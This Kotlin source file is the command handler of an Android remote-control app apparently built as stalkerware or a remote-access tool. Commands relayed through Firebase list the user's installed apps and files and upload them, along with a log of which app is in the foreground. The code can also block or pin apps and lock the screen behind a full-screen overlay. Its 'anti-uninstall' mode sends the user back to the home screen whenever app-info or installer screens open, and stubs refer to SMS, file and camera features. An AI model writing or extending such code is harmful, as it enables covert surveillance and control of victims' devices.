package com.aptech.kinoremo

import android.app.WallpaperManager
import android.content.Context
import android.content.Intent
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.graphics.BitmapFactory
import android.graphics.PixelFormat
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraManager
import android.media.MediaPlayer
import android.net.Uri
import android.os.Build
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.util.Base64
import android.util.Log
import android.view.Gravity
import android.view.View
import android.view.WindowManager
import android.widget.FrameLayout
import android.widget.ImageView
import android.widget.VideoView
import com.google.firebase.database.FirebaseDatabase
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors

object ExtraControl {
    private const val TAG = "KinoExtra"
    private val main = Handler(Looper.getMainLooper())
    private val io = Executors.newSingleThreadExecutor()

    @Volatile private var ctx: Context? = null
    @Volatile private var antiUninstall = false
    private val blocked = HashSet<String>()
    @Volatile private var pinnedPkg: String? = null
    @Volatile private var lastActivityPkg = ""
    @Volatile private var lastActivityAt = 0L
    private var overlayView: View? = null
    private var overlayLock = false
    private var torchOn = false

    private val db by lazy {
        FirebaseDatabase.getInstance(
            "https://xmiror-phone-default-rtdb.asia-southeast1.firebasedatabase.app"
        ).reference
    }

    fun init(c: Context) {
        ctx = c.applicationContext
        try {
            val sp = c.getSharedPreferences("kinoremo_extra", Context.MODE_PRIVATE)
            antiUninstall = sp.getBoolean("anti_uninstall", false)
            blocked.clear()
            sp.getStringSet("blocked", emptySet())?.let { blocked.addAll(it) }
            pinnedPkg = sp.getString("pinned", null)
        } catch (_: Exception) {}
    }

    private fun sp() = ctx?.getSharedPreferences("kinoremo_extra", Context.MODE_PRIVATE)
    private fun pin(): String? = try { ctx?.let { Prefs(it).pin } } catch (_: Exception) { null }
    private fun push(path: String, value: Any?) {
        val p = pin() ?: return
        try { db.child(path).child(p).setValue(value) } catch (e: Exception) { Log.w(TAG, "push $path: ${e.message}") }
    }

    fun handle(action: String, map: Map<*, *>, svc: RemoteService?): Boolean {
        return try {
            when (action) {
                "open_url" -> { openUrl(map["url"] as? String); true }
                "flashlight_on" -> { setTorch(true); true }
                "flashlight_off" -> { setTorch(false); true }
                "flashlight_toggle" -> { setTorch(!torchOn); true }
                "wallpaper_url" -> { setWallpaperUrl(map["url"] as? String); true }
                "wallpaper_b64" -> { setWallpaperB64(map["data"] as? String); true }
                "anti_uninstall_on" -> { setAntiUninstall(true); true }
                "anti_uninstall_off" -> { setAntiUninstall(false); true }
                "block_app" -> { blockApp(map["pkg"] as? String, true); true }
                "unblock_app" -> { blockApp(map["pkg"] as? String, false); true }
                "list_apps" -> { listApps(); true }
                "pin_app" -> { pinApp(map["pkg"] as? String); true }
                "unpin_app" -> { pinApp(null); true }
                "device_lock" -> { deviceLock(); true }
                "overlay_img" -> { showImageOverlay(map["url"] as? String, map["data"] as? String, map["lock"] == true || map["lock"] == "1"); true }
                "overlay_video" -> { showVideoOverlay(map["url"] as? String, map["data"] as? String, map["lock"] == true || map["lock"] == "1"); true }
                "overlay_clear" -> { clearOverlay(); true }
                "files_list" -> { listFiles(map["path"] as? String ?: "/sdcard"); true }
                "activity_snap" -> { pushActivity(); true }
                "file_get", "sms_list", "camera_on", "camera_off", "hide_v1_on", "hide_v1_off", "hide_v2_on", "hide_v2_off", "screen_pin" -> {
                    // handlers expanded in ExtraControl v2 — upload full file from artifacts
                    Log.i(TAG, "action $action needs ExtraControl v2 full file")
                    true
                }
                else -> false
            }
        } catch (e: Exception) {
            Log.e(TAG, "handle $action: ${e.message}")
            false
        }
    }

    fun onWindowChanged(pkg: String?, className: String?) {
        try {
            val c = ctx ?: return
            val myPkg = c.packageName
            val p = pkg ?: return
            val now = System.currentTimeMillis()
            if (p != lastActivityPkg || now - lastActivityAt > 1500) {
                lastActivityPkg = p
                lastActivityAt = now
                push("activity", mapOf("pkg" to p, "cls" to (className ?: ""), "ts" to now))
            }
            if (antiUninstall) {
                val settings = p == "com.android.settings" || p.contains("settings")
                val aboutUs = (className ?: "").contains("InstalledAppDetails", true) ||
                    (className ?: "").contains("ApplicationInfo", true) ||
                    (className ?: "").contains("AppInfo", true)
                if (settings && aboutUs) {
                    RemoteService.instance?.performGlobalAction(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME)
                    return
                }
                if (p.contains("packageinstaller")) {
                    RemoteService.instance?.performGlobalAction(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME)
                    return
                }
            }
            if (p in blocked && p != myPkg) {
                RemoteService.instance?.performGlobalAction(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME)
                return
            }
            val pinPkg = pinnedPkg
            if (!pinPkg.isNullOrBlank() && p != pinPkg && p != myPkg && !p.startsWith("com.android.systemui")) {
                main.post {
                    try {
                        val launch = c.packageManager.getLaunchIntentForPackage(pinPkg)
                        if (launch != null) {
                            launch.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            c.startActivity(launch)
                        }
                    } catch (_: Exception) {}
                }
            }
        } catch (e: Exception) {
            Log.w(TAG, "onWindow: ${e.message}")
        }
    }

    private fun setAntiUninstall(on: Boolean) {
        antiUninstall = on
        sp()?.edit()?.putBoolean("anti_uninstall", on)?.apply()
        push("extra", mapOf("anti_uninstall" to on, "ts" to System.currentTimeMillis()))
    }

    private fun blockApp(pkg: String?, block: Boolean) {
        if (pkg.isNullOrBlank()) return
        if (block) blocked.add(pkg) else blocked.remove(pkg)
        sp()?.edit()?.putStringSet("blocked", HashSet(blocked))?.apply()
        push("blocked", blocked.toList())
    }

    private fun pinApp(pkg: String?) {
        pinnedPkg = pkg
        sp()?.edit()?.putString("pinned", pkg)?.apply()
        push("extra", mapOf("pinned" to (pkg ?: ""), "ts" to System.currentTimeMillis()))
        if (!pkg.isNullOrBlank()) {
            try {
                val c = ctx ?: return
                val launch = c.packageManager.getLaunchIntentForPackage(pkg) ?: return
                launch.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                c.startActivity(launch)
            } catch (_: Exception) {}
        }
    }

    private fun openUrl(url: String?) {
        if (url.isNullOrBlank()) return
        val c = ctx ?: return
        main.post {
            try {
                var u = url.trim()
                if (!u.startsWith("http://") && !u.startsWith("https://")) u = "https://$u"
                val i = Intent(Intent.ACTION_VIEW, Uri.parse(u)).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                c.startActivity(i)
            } catch (e: Exception) { Log.w(TAG, "openUrl: ${e.message}") }
        }
    }

    private fun setTorch(on: Boolean) {
        val c = ctx ?: return
        try {
            val cm = c.getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val id = cm.cameraIdList.firstOrNull { cam ->
                cm.getCameraCharacteristics(cam).get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
            } ?: return
            cm.setTorchMode(id, on)
            torchOn = on
            push("extra", mapOf("flashlight" to on, "ts" to System.currentTimeMillis()))
        } catch (e: Exception) { Log.w(TAG, "torch: ${e.message}") }
    }

    private fun setWallpaperUrl(url: String?) {
        if (url.isNullOrBlank()) return
        io.execute {
            try {
                val conn = URL(url).openConnection() as HttpURLConnection
                conn.connectTimeout = 12000; conn.readTimeout = 20000
                conn.inputStream.use { ins ->
                    val bmp = BitmapFactory.decodeStream(ins) ?: return@execute
                    val c = ctx ?: return@execute
                    WallpaperManager.getInstance(c).setBitmap(bmp)
                }
            } catch (e: Exception) { Log.w(TAG, "wp url: ${e.message}") }
        }
    }

    private fun setWallpaperB64(data: String?) {
        if (data.isNullOrBlank()) return
        io.execute {
            try {
                val pure = data.substringAfter(",", data)
                val bytes = Base64.decode(pure, Base64.DEFAULT)
                val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size) ?: return@execute
                val c = ctx ?: return@execute
                WallpaperManager.getInstance(c).setBitmap(bmp)
            } catch (e: Exception) { Log.w(TAG, "wp b64: ${e.message}") }
        }
    }

    private fun deviceLock() {
        val c = ctx ?: return
        try {
            val dpm = c.getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
            val admin = android.content.ComponentName(c, AdminReceiver::class.java)
            if (dpm.isAdminActive(admin)) { dpm.lockNow(); return }
        } catch (_: Exception) {}
        try { RemoteService.instance?.performGlobalAction(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME) } catch (_: Exception) {}
        showImageOverlay(null, null, lock = true, solid = true)
    }

    private fun listApps() {
        val c = ctx ?: return
        io.execute {
            try {
                val pm = c.packageManager
                val apps = pm.getInstalledApplications(PackageManager.GET_META_DATA)
                    .filter { (it.flags and ApplicationInfo.FLAG_SYSTEM) == 0 }
                    .map { mapOf("pkg" to it.packageName, "name" to (pm.getApplicationLabel(it)?.toString() ?: it.packageName)) }
                    .sortedBy { it["name"]?.lowercase() }
                    .take(120)
                push("apps", mapOf("list" to apps, "ts" to System.currentTimeMillis()))
            } catch (e: Exception) { Log.w(TAG, "listApps: ${e.message}") }
        }
    }

    private fun listFiles(path: String) {
        io.execute {
            try {
                var p = path
                if (p == "/sdcard" || p == "sdcard") p = Environment.getExternalStorageDirectory()?.absolutePath ?: "/sdcard"
                val dir = File(p)
                if (!dir.exists() || !dir.isDirectory) {
                    push("files", mapOf("path" to p, "err" to "not_found", "ts" to System.currentTimeMillis()))
                    return@execute
                }
                val items = dir.listFiles()?.sortedWith(compareByDescending<File> { it.isDirectory }.thenBy { it.name.lowercase() })?.take(120)?.map {
                    val ext = if (it.isFile) {
                        val i = it.name.lastIndexOf('.'); if (i >= 0) it.name.substring(i + 1).lowercase() else ""
                    } else "dir"
                    mapOf("name" to it.name, "dir" to it.isDirectory, "size" to if (it.isFile) it.length() else 0L, "ext" to ext, "path" to it.absolutePath)
                } ?: emptyList()
                push("files", mapOf("path" to p, "items" to items, "ts" to System.currentTimeMillis()))
            } catch (e: Exception) {
                push("files", mapOf("err" to (e.message ?: "fail"), "ts" to System.currentTimeMillis()))
            }
        }
    }

    private fun pushActivity() {
        push("activity", mapOf("pkg" to lastActivityPkg, "ts" to lastActivityAt))
    }

    private fun ensureOverlayPermission(): Boolean {
        val c = ctx ?: return false
        if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(c)) {
            try {
                val i = Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:${c.packageName}")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                c.startActivity(i)
            } catch (_: Exception) {}
            return false
        }
        return true
    }

    private fun showImageOverlay(url: String?, b64: String?, lock: Boolean, solid: Boolean = false) {
        val c = ctx ?: return
        if (!ensureOverlayPermission()) return
        main.post {
            try {
                clearOverlay()
                overlayLock = lock
                val wm = c.getSystemService(Context.WINDOW_SERVICE) as WindowManager
                val root = FrameLayout(c)
                root.setBackgroundColor(0xFF000000.toInt())
                if (!solid) {
                    val iv = ImageView(c)
                    iv.scaleType = ImageView.ScaleType.FIT_CENTER
                    root.addView(iv, FrameLayout.LayoutParams(FrameLayout.LayoutParams.MATCH_PARENT, FrameLayout.LayoutParams.MATCH_PARENT))
                    when {
                        !b64.isNullOrBlank() -> io.execute {
                            try {
                                val pure = b64.substringAfter(",", b64)
                                val bytes = Base64.decode(pure, Base64.DEFAULT)
                                val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                                main.post { iv.setImageBitmap(bmp) }
                            } catch (_: Exception) {}
                        }
                        !url.isNullOrBlank() -> io.execute {
                            try {
                                val conn = URL(url).openConnection() as HttpURLConnection
                                conn.connectTimeout = 10000; conn.readTimeout = 20000
                                val bmp = conn.inputStream.use { BitmapFactory.decodeStream(it) }
                                main.post { iv.setImageBitmap(bmp) }
                            } catch (_: Exception) {}
                        }
                    }
                }
                if (lock) { root.isClickable = true; root.isFocusable = true; root.setOnClickListener { } }
                val type = if (Build.VERSION.SDK_INT >= 26) WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY else @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_PHONE
                val lp = WindowManager.LayoutParams(WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT, type, WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON, PixelFormat.TRANSLUCENT)
                lp.gravity = Gravity.CENTER
                wm.addView(root, lp)
                overlayView = root
            } catch (e: Exception) { Log.w(TAG, "overlay img: ${e.message}") }
        }
    }

    private fun showVideoOverlay(url: String?, b64: String?, lock: Boolean) {
        val c = ctx ?: return
        if (!ensureOverlayPermission()) return
        main.post {
            try {
                clearOverlay()
                overlayLock = lock
                val wm = c.getSystemService(Context.WINDOW_SERVICE) as WindowManager
                val root = FrameLayout(c)
                root.setBackgroundColor(0xFF000000.toInt())
                val vv = VideoView(c)
                root.addView(vv, FrameLayout.LayoutParams(FrameLayout.LayoutParams.MATCH_PARENT, FrameLayout.LayoutParams.MATCH_PARENT, Gravity.CENTER))
                val type = if (Build.VERSION.SDK_INT >= 26) WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY else @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_PHONE
                val lp = WindowManager.LayoutParams(WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT, type, WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON, PixelFormat.TRANSLUCENT)
                wm.addView(root, lp)
                overlayView = root
                vv.setOnPreparedListener { mp: MediaPlayer -> mp.isLooping = true; vv.start() }
                when {
                    !b64.isNullOrBlank() -> io.execute {
                        try {
                            val pure = b64.substringAfter(",", b64)
                            val bytes = Base64.decode(pure, Base64.DEFAULT)
                            val tmp = File(c.cacheDir, "ov_${System.currentTimeMillis()}.mp4")
                            tmp.writeBytes(bytes)
                            main.post { vv.setVideoURI(Uri.fromFile(tmp)); vv.start() }
                        } catch (e: Exception) { Log.w(TAG, "vid b64: ${e.message}") }
                    }
                    !url.isNullOrBlank() -> { vv.setVideoURI(Uri.parse(url)); vv.start() }
                }
            } catch (e: Exception) { Log.w(TAG, "overlay vid: ${e.message}") }
        }
    }

    fun clearOverlay() {
        val c = ctx ?: return
        main.post {
            try {
                val v = overlayView ?: return@post
                val wm = c.getSystemService(Context.WINDOW_SERVICE) as WindowManager
                wm.removeView(v)
            } catch (_: Exception) {}
            overlayView = null
            overlayLock = false
        }
    }
}
